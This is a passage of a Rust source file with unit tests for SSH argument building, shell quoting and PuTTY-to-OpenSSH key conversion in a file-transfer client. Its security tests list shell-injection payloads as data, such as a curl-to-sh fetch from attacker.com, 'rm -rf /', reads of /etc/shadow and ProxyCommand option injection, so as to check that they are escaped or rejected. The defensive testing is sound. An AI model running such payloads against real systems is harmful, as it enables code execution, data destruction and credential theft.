    // 1. Variable $TERMINAL si définie. Elle peut contenir des options, éventuellement entre
    //    guillemets (`alacritty -o 'font.size=12'`) ; une valeur mal formée est ignorée.
    if let Some(words) = std::env::var("TERMINAL")
        .ok()
        .and_then(|t| split_command_line(&t))
    {
        if let Some((bin, rest)) = words.split_first() {
            let extra: Vec<&str> = rest.iter().map(String::as_str).collect();
            if spawn_linux_terminal(bin, &extra, program, args, path_env) {
                return Ok(());
            }
        }
    }

    // 2. Détection séquentielle des émulateurs courants
    for term in LINUX_TERMINALS {
        if find_in_path(term).is_some() && spawn_linux_terminal(term, &[], program, args, path_env)
        {
            return Ok(());
        }
    }

    Err({
        let terminals = LINUX_TERMINALS.join(", ");
        coded(
            "terminal.none_found",
            format!("No supported terminal emulator found ({terminals})"),
        )
        .with("terminals", terminals)
    })
}

// ---------------------------------------------------------------------------
// Tests unitaires
// ---------------------------------------------------------------------------
#[cfg(test)]
mod tests {
    use super::*;
    use crate::error::internal;

    #[test]
    fn test_split_command_line() {
        let split = |s: &str| split_command_line(s);
        assert_eq!(split("kitty").unwrap(), ["kitty"]);
        assert_eq!(
            split("  kitty   --single-instance ").unwrap(),
            ["kitty", "--single-instance"]
        );
        assert_eq!(
            split("alacritty -o 'font.size=12' --title \"My term\"").unwrap(),
            ["alacritty", "-o", "font.size=12", "--title", "My term"]
        );
        assert_eq!(
            split(r#"a\ b "c\"d" 'e\f'"#).unwrap(),
            ["a b", "c\"d", "e\\f"]
        );
        assert_eq!(split("x ''").unwrap(), ["x", ""]);
        assert_eq!(split("echo $HOME").unwrap(), ["echo", "$HOME"]);
        assert!(split("").unwrap().is_empty());
        assert!(split("kitty 'unterminated").is_none());
        assert!(split("kitty \"unterminated").is_none());
        assert!(split("kitty \\").is_none());
    }

    #[test]
    fn test_linux_terminal_exec_args() {
        assert_eq!(linux_terminal_exec_args("gnome-terminal"), ["--"]);
        assert_eq!(linux_terminal_exec_args("ptyxis"), ["--"]);
        assert_eq!(linux_terminal_exec_args("/usr/bin/kgx"), ["--"]);
        assert_eq!(linux_terminal_exec_args("wezterm"), ["start", "--"]);
        assert!(linux_terminal_exec_args("kitty").is_empty());
        assert!(linux_terminal_exec_args("foot").is_empty());
        assert_eq!(linux_terminal_exec_args("xfce4-terminal"), ["-x"]);
        assert_eq!(linux_terminal_exec_args("konsole"), ["-e"]);
        assert_eq!(linux_terminal_exec_args("x-terminal-emulator"), ["-e"]);
    }

    fn create_dummy_profile(
        id: &str,
        storage_type: &str,
        host: Option<&str>,
        port: Option<u16>,
        user: Option<&str>,
        key_path: Option<&str>,
    ) -> ConnectionProfile {
        ConnectionProfile {
            all_buckets: false,
            rclone_crypt: false,
            id: id.to_string(),
            name: id.to_string(),
            storage_type: storage_type.to_string(),
            endpoint: None,
            bucket: None,
            region: None,
            access_key: None,
            host: host.map(String::from),
            port,
            username: user.map(String::from),
            auth_type: None,
            key_path: key_path.map(String::from),
            agent_socket: None,
            is_favorite: false,
            use_sudo: false,
            label: None,
            label_color: None,
            confirm_changes: false,
            bastion: None,
            proxy: None,
            kube_context: None,
            namespace: None,
            kubeconfig_path: None,
            kubectl_path: None,
            folder: None,
            shared_source: None,
            overridden_fields: Vec::new(),
            orphan: false,
        }
    }

    // Fixtures PuTTY (même clé Ed25519 en clair et chiffrée avec la passphrase « 123 »),
    // issues des exemples de test de la crate `ssh-key`.
    const PPK_ED25519: &str = "PuTTY-User-Key-File-3: ssh-ed25519
Encryption: none
Comment: user@example.com
Public-Lines: 2
AAAAC3NzaC1lZDI1NTE5AAAAILM+rvN+ot98qgEN796jTiQfZfG1KaT0PtFDJ/XF
Sqti
Private-Lines: 1
AAAAILYGwiLRDBba4WxwpNRRc0cuxhfgXGVpINJuVsCPtZHt
Private-MAC: 94140d0344fad6aa1bf7b71e9c93db11ccac8a232f8a51e11c024869d608c82d
";
    const PPK_ED25519_ENC: &str = "PuTTY-User-Key-File-3: ssh-ed25519
Encryption: aes256-cbc
Comment: user@example.com
Public-Lines: 2
AAAAC3NzaC1lZDI1NTE5AAAAILM+rvN+ot98qgEN796jTiQfZfG1KaT0PtFDJ/XF
Sqti
Key-Derivation: Argon2id
Argon2-Memory: 8192
Argon2-Passes: 34
Argon2-Parallelism: 1
Argon2-Salt: 63d1d43f7bf7700720496646a2f5ec17
Private-Lines: 1
DyWtExZ3dxFutnb12tIwXBC6kWdozrvP+r6faHKBGDb4+qEar9XBiC0BmGySMHUi
Private-MAC: 52fd00d4ef47ebc506e4e709486c0c6bc0606e24fe2c6cb1b3d168f4da238a66
";

    fn temp_dir(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "orbit-ppk-test-{tag}-{}-{}",
            std::process::id(),
            fastrand::u64(..)
        ));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn test_ppk_to_openssh_unencrypted() {
        let out = ppk_to_openssh(PPK_ED25519, || -> Result<Option<String>, ErrorDetail> {
            panic!("clé non chiffrée")
        })
        .unwrap();
        let key = PrivateKey::from_openssh(out.as_str()).unwrap();
        assert!(!key.is_encrypted());
        let original = PrivateKey::from_ppk(PPK_ED25519, None).unwrap();
        assert_eq!(
            key.public_key().key_data(),
            original.public_key().key_data()
        );
    }

    #[test]
    fn test_ppk_to_openssh_encrypted_keeps_passphrase() {
        let out = ppk_to_openssh(PPK_ED25519_ENC, || Ok(Some("123".into()))).unwrap();
        let key = PrivateKey::from_openssh(out.as_str()).unwrap();
        assert!(key.is_encrypted(), "la copie doit rester chiffrée");
        let decrypted = key.decrypt("123").unwrap();
        let original = PrivateKey::from_ppk(PPK_ED25519, None).unwrap();
        assert_eq!(decrypted.key_data(), original.key_data());
    }

    #[test]
    fn test_ppk_to_openssh_encrypted_without_passphrase() {
        let Err(err) = ppk_to_openssh(PPK_ED25519_ENC, || Ok(None)) else {
            panic!("une clé chiffrée sans passphrase doit échouer");
        };
        assert_eq!(err.code, "terminal.ppk_passphrase_required");
        assert!(ppk_to_openssh(PPK_ED25519_ENC, || Ok(Some("faux".into()))).is_err());
    }

    #[test]
    fn test_openssh_key_for_ignores_non_ppk() {
        let dir = temp_dir("nonppk");
        let key = dir.join("id_ed25519");
        std::fs::write(&key, "-----BEGIN OPENSSH PRIVATE KEY-----\n").unwrap();
        let out = dir.join("out");
        let res = openssh_key_for(
            key.to_str().unwrap(),
            Some(&out),
            || -> Result<Option<String>, ErrorDetail> { panic!("pas de trousseau") },
        );
        assert_eq!(res.unwrap(), None);
        assert_eq!(
            openssh_key_for(dir.join("absente").to_str().unwrap(), Some(&out), || Ok(
                None
            ))
            .unwrap(),
            None
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_prepare_profile_converts_target_and_bastion_ppk() {
        let dir = temp_dir("prepare");
        let target_key = dir.join("target.ppk");
        let bastion_key = dir.join("bastion.ppk");
        std::fs::write(&target_key, PPK_ED25519).unwrap();
        std::fs::write(&bastion_key, PPK_ED25519_ENC).unwrap();
        let out = dir.join("out");

        let mut profile = create_dummy_profile(
            "p1",
            "sftp",
            Some("srv"),
            None,
            Some("bob"),
            Some(target_key.to_str().unwrap()),
        );
        profile.bastion = Some(BastionConfig {
            enabled: true,
            host: Some("jump".into()),
            key_path: Some(bastion_key.to_str().unwrap().into()),
            ..Default::default()
        });

        let asked = std::cell::RefCell::new(Vec::new());
        let lookup = |id: &str| {
            asked.borrow_mut().push(id.to_string());
            Ok(Some("123".to_string()))
        };
        let prepared = prepare_profile_for_openssh(&profile, &[], Some(&out), &lookup).unwrap();

        // Seule la clé chiffrée (bastion) a nécessité le trousseau, avec l'identifiant du bastion.
        assert_eq!(*asked.borrow(), vec!["p1:bastion".to_string()]);

        let target = PathBuf::from(prepared.key_path.as_deref().unwrap());
        assert!(target.starts_with(&out));
        PrivateKey::from_openssh(std::fs::read_to_string(&target).unwrap()).unwrap();

        let b_key = prepared
            .bastion
            .as_ref()
            .unwrap()
            .key_path
            .as_deref()
            .unwrap();
        assert!(Path::new(b_key).starts_with(&out));
        assert_ne!(target, PathBuf::from(b_key));

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&target).unwrap().permissions().mode();
            assert_eq!(mode & 0o777, 0o600);
        }

        // Les arguments `ssh` pointent vers les copies OpenSSH, plus vers les .ppk.
        let args = build_ssh_args(&prepared, &[], None).unwrap();
        assert!(!args.iter().any(|a| a.contains(".ppk")));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_ppk_keyring_error_is_not_missing_passphrase() {
        let Err(err) = ppk_to_openssh(PPK_ED25519_ENC, || Err(internal("keychain locked"))) else {
            panic!("une erreur du trousseau doit être remontée");
        };
        assert_eq!(err, internal("keychain locked"));
    }

    #[test]
    fn test_openssh_key_for_requires_dir_only_for_ppk() {
        let dir = temp_dir("nodir");
        let ppk = dir.join("k.ppk");
        std::fs::write(&ppk, PPK_ED25519).unwrap();
        let plain = dir.join("id_ed25519");
        std::fs::write(&plain, "-----BEGIN OPENSSH PRIVATE KEY-----\n").unwrap();

        assert!(openssh_key_for(ppk.to_str().unwrap(), None, || Ok(None)).is_err());
        assert_eq!(
            openssh_key_for(plain.to_str().unwrap(), None, || Ok(None)).unwrap(),
            None
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_write_private_key_file_replaces_atomically() {
        let dir = temp_dir("atomic");
        let path = dir.join("key");
        write_private_key_file(&path, "ancienne").unwrap();
        write_private_key_file(&path, "nouvelle").unwrap();
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "nouvelle");
        // Aucun fichier temporaire ne traîne.
        assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 1);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn test_write_private_key_file_does_not_follow_symlink() {
        let dir = temp_dir("symlink");
        let victim = dir.join("victim");
        std::fs::write(&victim, "intact").unwrap();
        let path = dir.join("key");
        std::os::unix::fs::symlink(&victim, &path).unwrap();

        write_private_key_file(&path, "secret").unwrap();

        assert_eq!(std::fs::read_to_string(&victim).unwrap(), "intact");
        let meta = std::fs::symlink_metadata(&path).unwrap();
        assert!(meta.file_type().is_file());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn test_ensure_private_dir_rejects_symlink_and_sets_mode() {
        use std::os::unix::fs::PermissionsExt;
        let dir = temp_dir("privdir");
        let real = dir.join("real");
        ensure_private_dir(&real).unwrap();
        let mode = std::fs::metadata(&real).unwrap().permissions().mode();
        assert_eq!(mode & 0o777, 0o700);

        let link = dir.join("link");
        std::os::unix::fs::symlink(&real, &link).unwrap();
        assert!(ensure_private_dir(&link).is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_escape_single_quotes() {
        assert_eq!(escape_single_quotes("simple"), "simple");
        assert_eq!(escape_single_quotes("it's cool"), "it'\\''s cool");
        assert_eq!(escape_single_quotes("a'b'c"), "a'\\''b'\\''c");
    }

    #[test]
    fn test_posix_quote() {
        assert_eq!(posix_quote("normal"), "'normal'");
        assert_eq!(posix_quote("has space and $VAR"), "'has space and $VAR'");
        assert_eq!(posix_quote("has 'quote'"), "'has '\\''quote'\\'''");
    }

    #[test]
    fn test_powershell_quote() {
        assert_eq!(powershell_quote("normal"), "'normal'");
        assert_eq!(powershell_quote("has 'quote'"), "'has ''quote'''");
        // Typographic apostrophes close a PowerShell string too.
        assert_eq!(
            powershell_quote("ctx\u{2019}; calc; \u{2018}x\u{201A}\u{201B}"),
            "'ctx\u{2019}\u{2019}; calc; \u{2018}\u{2018}x\u{201A}\u{201A}\u{201B}\u{201B}'"
        );
    }

    #[test]
    fn test_build_ssh_args_simple() {
        let prof = create_dummy_profile(
            "p1",
            "sftp",
            Some("example.com"),
            Some(22),
            Some("ubuntu"),
            None,
        );
        let args = build_ssh_args(&prof, &[], None).unwrap();
        assert_eq!(args, vec!["-p", "22", "--", "ubuntu@example.com"]);
    }

    #[test]
    fn test_build_ssh_args_custom_port_and_key() {
        let prof = create_dummy_profile(
            "p2",
            "sftp",
            Some("192.168.1.100"),
            Some(2222),
            Some("admin"),
            Some("/tmp/test_key"),
        );
        let args = build_ssh_args(&prof, &[], None).unwrap();
        assert_eq!(
            args,
            vec![
                "-p",
                "2222",
                "-i",
                "/tmp/test_key",
                "--",
                "admin@192.168.1.100"
            ]
        );
    }

    #[test]
    fn test_build_ssh_args_with_remote_path_order_and_whitespace() {
        let prof = create_dummy_profile(
            "p3",
            "sftp",
            Some("server.org"),
            Some(22),
            Some("deploy"),
            None,
        );
        // Doit préserver les espaces début/fin sans trim
        let args = build_ssh_args(&prof, &[], Some(" /var/www/my app's folder ")).unwrap();
        // -t DOIT précéder la destination deploy@server.org
        assert_eq!(
            args,
            vec![
                "-p",
                "22",
                "-t",
                "--",
                "deploy@server.org",
                "cd ' /var/www/my app'\\''s folder ' && exec $SHELL -l"
            ]
        );
    }

    #[test]
    fn test_build_ssh_args_inline_bastion_ipv6() {
        let mut prof = create_dummy_profile(
            "p4",
            "sftp",
            Some("target.internal"),
            Some(22),
            Some("root"),
            None,
        );
        prof.bastion = Some(BastionConfig {
            enabled: true,
            profile_id: None,
            host: Some("2001:db8::1".to_string()),
            port: Some(2200),
            username: Some("bastionuser".to_string()),
            auth_type: None,
            key_path: None,
            agent_socket: None,
            password: None,
            passphrase: None,
        });

        let args = build_ssh_args(&prof, &[], None).unwrap();
        assert_eq!(
            args,
            vec![
                "-p",
                "22",
                "-J",
                "bastionuser@[2001:db8::1]:2200",
                "--",
                "root@target.internal"
            ]
        );
    }

    #[test]
    fn test_identity_agent_option_quoting() {
        assert_eq!(
            identity_agent_option("/Users/me/Library/Group Containers/x/agent.sock"),
            "IdentityAgent=\"/Users/me/Library/Group Containers/x/agent.sock\""
        );
        assert_eq!(
            identity_agent_option(r"\\.\pipe\openssh-ssh-agent"),
            r#"IdentityAgent="\\\\.\\pipe\\openssh-ssh-agent""#
        );
        assert_eq!(
            identity_agent_option("/tmp/100%/a\"b"),
            r#"IdentityAgent="/tmp/100%%/a\"b""#
        );
    }

    #[test]
    fn test_build_ssh_args_with_agent_socket() {
        let mut prof = create_dummy_profile(
            "prof-agent",
            "sftp",
            Some("example.com"),
            Some(22),
            Some("dev"),
            Some("/keys/id_ed25519.pub"),
        );
        prof.agent_socket = Some("/tmp/agent.sock".to_string());
        let args = build_ssh_args(&prof, &[], None).unwrap();
        assert_eq!(
            args,
            vec![
                "-p",
                "22",
                "-o",
                "IdentityAgent=\"/tmp/agent.sock\"",
                "-i",
                "/keys/id_ed25519.pub",
                "--",
                "dev@example.com",
            ]
        );
    }

    #[test]
    fn test_build_ssh_args_bastion_with_key_uses_proxy_command() {
        let mut prof = create_dummy_profile(
            "p5",
            "sftp",
            Some("target.internal"),
            Some(22),
            Some("root"),
            None,
        );
        prof.bastion = Some(BastionConfig {
            enabled: true,
            profile_id: None,
            host: Some("jump.example.com".to_string()),
            port: Some(2222),
            username: Some("jumpuser".to_string()),
            auth_type: Some("key".to_string()),
            key_path: Some("/tmp/jump_key".to_string()),
            agent_socket: None,
            password: None,
            passphrase: None,
        });

        let args = build_ssh_args(&prof, &[], None).unwrap();
        assert_eq!(
            args,
            vec![
                "-p",
                "22",
                "-o",
                "ProxyCommand=ssh -W %h:%p -i '/tmp/jump_key' -p 2222 jumpuser@jump.example.com",
                "--",
                "root@target.internal"
            ]
        );
    }

    #[test]
    fn test_build_ssh_args_bastion_with_percent_in_key_path() {
        let mut prof = create_dummy_profile(
            "p5_percent",
            "sftp",
            Some("target.internal"),
            Some(22),
            Some("root"),
            None,
        );
        prof.bastion = Some(BastionConfig {
            enabled: true,
            profile_id: None,
            host: Some("jump%host.example.com".to_string()),
            port: Some(2222),
            username: Some("jumpuser".to_string()),
            auth_type: Some("key".to_string()),
            key_path: Some("/tmp/100%jump/key".to_string()),
            agent_socket: None,
            password: None,
            passphrase: None,
        });

        let args = build_ssh_args(&prof, &[], None).unwrap();
        assert_eq!(
            args,
            vec![
                "-p",
                "22",
                "-o",
                "ProxyCommand=ssh -W %h:%p -i '/tmp/100%%jump/key' -p 2222 jumpuser@jump%%host.example.com",
                "--",
                "root@target.internal"
            ]
        );
    }

    #[test]
    fn test_build_ssh_args_invalid_bastion_returns_error() {
        let mut prof = create_dummy_profile(
            "p6",
            "sftp",
            Some("target.internal"),
            Some(22),
            Some("root"),
            None,
        );
        prof.bastion = Some(BastionConfig {
            enabled: true,
            profile_id: None,
            host: None,
            port: None,
            username: None,
            auth_type: None,
            key_path: None,
            agent_socket: None,
            password: None,
            passphrase: None,
        });

        let err = build_ssh_args(&prof, &[], None).unwrap_err();
        assert_eq!(err.code, "config.bastion_host_required");
    }

    #[test]
    fn test_build_ssh_args_rejects_s3() {
        let prof = create_dummy_profile("p7", "s3", Some("bucket"), None, None, None);
        let err = build_ssh_args(&prof, &[], None).unwrap_err();
        assert_eq!(err.code, "terminal.sftp_only");
    }

    #[test]
    fn test_format_posix_command_line() {
        let args = vec![
            "-p".to_string(),
            "22".to_string(),
            "-t".to_string(),
            "user@target".to_string(),
            "cd '/var/log' && exec $SHELL -l".to_string(),
        ];
        let cmd = format_posix_command_line(&args);
        assert_eq!(
            cmd,
            "ssh '-p' '22' '-t' 'user@target' 'cd '\\''/var/log'\\'' && exec $SHELL -l'"
        );
    }

    #[test]
    fn test_format_powershell_command_line() {
        let args = vec![
            "-p".to_string(),
            "22".to_string(),
            "user@target".to_string(),
        ];
        let cmd = format_powershell_command_line(&args);
        assert_eq!(cmd, "& ssh @('-p', '22', 'user@target')");
    }

    // -----------------------------------------------------------------------
    // Tests de Sécurité Avancés (Injection, Fuzzing, Vulnérabilités Shell/OS)
    // -----------------------------------------------------------------------

    #[test]
    fn test_security_adversarial_remote_paths_injection() {
        let prof = create_dummy_profile(
            "sec1",
            "sftp",
            Some("server.corp"),
            Some(22),
            Some("secops"),
            None,
        );

        let attack_payloads = [
            // Command substitution
            "/var/log/`touch /tmp/pwned`",
            "/var/log/`id`",
            "/var/log/$(reboot)",
            "/var/log/$(curl -s http://attacker.com/malware | sh)",
            // Chained commands and operators
            "/var/log; rm -rf /",
            "/var/log && rm -rf ~",
            "/var/log || echo pwned",
            "/var/log | cat /etc/shadow",
            "/var/log & ping -c 1 127.0.0.1 &",
            // Redirections
            "/var/log > /dev/null",
            "/var/log < /etc/passwd",
            "/var/log >> /tmp/append",
            "/var/log 2>&1",
            // Variables and parameter expansion
            "/var/log/$HOME",
            "/var/log/${PATH}",
            "/var/log/$SHELL",
            "/var/log/$$",
            // Quotes, backslashes, metacharacters
            "/var/log/'single'\"double\"",
            "/var/log/test's folder/with spaces",
            "/var/log/\\;\\&\\|\\`\\$",
            // Newlines and carriage returns
            "/var/log\nrm -rf /",
            "/var/log\r\nreboot",
        ];

        for payload in attack_payloads {
            let args = build_ssh_args(&prof, &[], Some(payload)).expect("Should build args safely");

            // 1. Vérifier que chaque argument individuel est correctement POSIX-quoted et préserve fidèlement la valeur
            for arg in &args {
                let q = posix_quote(arg);
                assert!(q.starts_with('\''), "Must start with single quote");
                assert!(q.ends_with('\''), "Must end with single quote");
                // Décodage POSIX strict : strip quotes de début/fin et substitution de '\'' par '
                let inner = &q[1..q.len() - 1];
                let unquoted = inner.replace("'\\''", "'");
                assert_eq!(
                    &unquoted, arg,
                    "Decoded POSIX argument must match original value"
                );
            }

            // 2. Vérifier que la commande POSIX pour le script local ne contient aucun appel non échappé
            let posix_cmd = format_posix_command_line(&args);
            assert!(posix_cmd.starts_with("ssh "));

            // 3. Vérifier que la commande PowerShell n'utilise pas de syntaxe interpolée et préserve les valeurs
            let ps_cmd = format_powershell_command_line(&args);
            assert!(ps_cmd.starts_with("& ssh @("));
            assert!(ps_cmd.ends_with(')'));
            for arg in &args {
                let pq = powershell_quote(arg);
                assert!(pq.starts_with('\''));
                assert!(pq.ends_with('\''));
                let inner = &pq[1..pq.len() - 1];
                let unquoted = inner.replace("''", "'");
                assert_eq!(
                    &unquoted, arg,
                    "Decoded PowerShell argument must match original value"
                );
            }
        }
    }

    #[test]
    fn test_security_adversarial_profile_fields() {
        // Shell metacharacters in the host are refused before any command line is built.
        let bad_host = create_dummy_profile(
            "p_malicious_1",
            "sftp",
            Some("evil.com; rm -rf /"),
            Some(22),
            Some("user"),
            None,
        );
        assert!(build_ssh_args(&bad_host, &[], None).is_err());

        // Metacharacters in the user name stay inside one strictly quoted argument.
        let prof = create_dummy_profile(
            "p_malicious_2",
            "sftp",
            Some("srv.corp"),
            Some(2222),
            Some("admin'$(calc)'`whoami`"),
            Some("/tmp/key; touch /tmp/hacked"),
        );
        let args = build_ssh_args(&prof, &[], None).unwrap();
        let posix_cmd = format_posix_command_line(&args);
        assert!(posix_cmd.ends_with("'--' 'admin'\\''$(calc)'\\''`whoami`@srv.corp'"));
        let ps_cmd = format_powershell_command_line(&args);
        assert!(ps_cmd.starts_with("& ssh @("));
    }

    /// A destination starting with `-` would be parsed by `ssh` as an option:
    /// `-oProxyCommand=...` runs an arbitrary local command.
    #[test]
    fn test_security_option_injection_is_rejected() {
        let injected = "-oProxyCommand=sh -c 'touch /tmp/pwned'";
        let cases = [
            create_dummy_profile("u", "sftp", Some("srv.corp"), None, Some(injected), None),
            create_dummy_profile("h", "sftp", Some("-oProxyCommand=calc"), None, None, None),
            create_dummy_profile("n", "sftp", Some("srv.corp"), None, Some("bob\nx"), None),
        ];
        for prof in &cases {
            assert!(
                build_ssh_args(prof, &[], None).is_err(),
                "{:?}/{:?} must be rejected",
                prof.username,
                prof.host
            );
        }

        for (host, user) in [("-oProxyCommand=calc", None), ("jump.corp", Some(injected))] {
            let mut prof = create_dummy_profile("b", "sftp", Some("srv.corp"), None, None, None);
            prof.bastion = Some(BastionConfig {
                enabled: true,
                profile_id: None,
                host: Some(host.to_string()),
                port: None,
                username: user.map(String::from),
                auth_type: None,
                key_path: None,
                agent_socket: None,
                password: None,
                passphrase: None,
            });
            assert!(build_ssh_args(&prof, &[], None).is_err());
        }
    }

    /// Even for accepted values, the destination always follows `--`.
    #[test]
    fn test_destination_follows_end_of_options() {
        let prof = create_dummy_profile("d", "sftp", Some("srv.corp"), None, Some("me"), None);
        let args = build_ssh_args(&prof, &[], Some("/tmp")).unwrap();
        let dash = args.iter().position(|a| a == "--").unwrap();
        assert_eq!(args[dash + 1], "me@srv.corp");
        assert!(args[..dash].iter().all(|a| !a.contains("srv.corp")));
    }

    #[test]
    fn test_escape_wt_args_neutralises_subcommand_separator() {
        let prof = create_dummy_profile("w", "sftp", Some("srv.corp"), None, Some("me"), None);
        let args = build_ssh_args(&prof, &[], Some("/data/x ; new-tab calc")).unwrap();
        let escaped = escape_wt_args(&args);
        for arg in &escaped {
            // Every `;` must be preceded by a backslash.
            let bytes = arg.as_bytes();
            for (i, b) in bytes.iter().enumerate() {
                if *b == b';' {
                    assert!(i > 0 && bytes[i - 1] == b'\\', "unescaped ';' in {arg:?}");
                }
            }
        }
        assert_eq!(
            escaped.last().unwrap(),
            "cd '/data/x \\; new-tab calc' && exec $SHELL -l"
        );
        assert_eq!(escape_wt_args(&["a;b;".to_string()]), vec!["a\\;b\\;"]);
    }

    /// OpenSSH runs ProxyCommand through a shell: profile fields must not reach it as code.
    #[test]
    fn test_security_bastion_proxy_command_rejects_shell_metacharacters() {
        let bastion = |host: &str, user: &str| BastionConfig {
            enabled: true,
            profile_id: None,
            host: Some(host.to_string()),
            port: Some(22),
            username: Some(user.to_string()),
            auth_type: Some("key".to_string()),
            key_path: Some("/tmp/jump_key".to_string()),
            agent_socket: None,
            password: None,
            passphrase: None,
        };
        for (host, user) in [
            ("jump.example", "x$(touch /tmp/pwned)"),
            ("jump.example", "x`id`"),
            ("jump.example", "a&calc"),
            ("jump.example", "a'b"),
            ("jump.example", "~root"),
            ("$(id).example", "ops"),
            ("jump.example", "a\\b"),
        ] {
            assert!(
                build_bastion_routing(&bastion(host, user), &[]).is_err(),
                "{user}@{host} must be rejected"
            );
        }

        let ok = build_bastion_routing(&bastion("2001:db8::1", "first.last+ops"), &[]).unwrap();
        assert!(matches!(
            ok,
            Some(BastionRouting::ProxyCommand(ref c)) if c.ends_with(" first.last+ops@[2001:db8::1]")
        ));
    }

    #[test]
    fn test_security_posix_quote_invariants() {
        // Teste diverses chaînes complexes et vérifie que posix_quote produit un littéral strict
        let test_cases = [
            "",
            "normal",
            " ",
            "   ",
            "\"double quotes\"",
            "'single quotes'",
            "'''",
            "$VAR ${VAR} $() `command`",
            "\\n \\r \\t \\0",
            "a'b\"c$d`e\\f;g&h|i<j>k",
        ];

        for case in test_cases {
            let quoted = posix_quote(case);
            assert!(quoted.starts_with('\''), "Must start with single quote");
            assert!(quoted.ends_with('\''), "Must end with single quote");
            let inner = &quoted[1..quoted.len() - 1];
            let unquoted = inner.replace("'\\''", "'");
            assert_eq!(
                &unquoted, case,
                "Decoded quoted string must round-trip exactly"
            );
        }
    }

    #[test]
    fn test_security_macos_temp_script_exclusive_creation() {
        // Vérifie que create_new(true) échoue si un fichier préexiste (protection contre symlink race)
        let unique_name = format!(
            "orbit-sec-test-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        );
        let isolated_dir = std::env::temp_dir().join(&unique_name);
        std::fs::create_dir_all(&isolated_dir).unwrap();
        let test_file = isolated_dir.join("test.command");

        struct DirCleanup(PathBuf);
        impl Drop for DirCleanup {
            fn drop(&mut self) {
                let _ = std::fs::remove_dir_all(&self.0);
            }
        }
        let _guard = DirCleanup(isolated_dir);

        // 1. Créer le fichier initialement avec create_new(true)
        let initial = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&test_file);
        assert!(
            initial.is_ok(),
            "Initial exclusive file creation must succeed"
        );

        // 2. Tenter d'ouvrir une seconde fois avec create_new(true)
        let second = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&test_file);

        // Doit échouer avec AlreadyExists
        assert!(
            second.is_err(),
            "create_new must fail if file already exists"
        );
        let err = second.unwrap_err();
        assert_eq!(err.kind(), std::io::ErrorKind::AlreadyExists);
    }
}
